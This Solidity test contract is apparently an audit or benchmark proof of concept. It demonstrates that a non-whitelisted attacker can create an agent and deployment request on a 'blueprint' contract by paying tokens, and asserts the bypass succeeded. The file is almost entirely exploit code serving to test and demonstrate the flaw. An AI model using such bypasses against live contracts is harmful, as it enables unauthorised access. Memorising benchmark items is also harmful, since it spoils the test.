// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_485_L09_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // attacker is NOT whitelisted and holds NO NFT
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted?");

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (pid, "prop", address(0), "https://server", address(mockToken))
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-whitelisted user could not create agent via token payment");

        // assert the forbidden effect: agent/deployment request created for attacker
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request created");
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertTrue(ids.length == 1, "deployment id list empty");

        // fee was taken from attacker (paid path, not free whitelist path)
        assertEq(mockToken.balanceOf(attacker), 900e18, "cost not charged");
    }
}
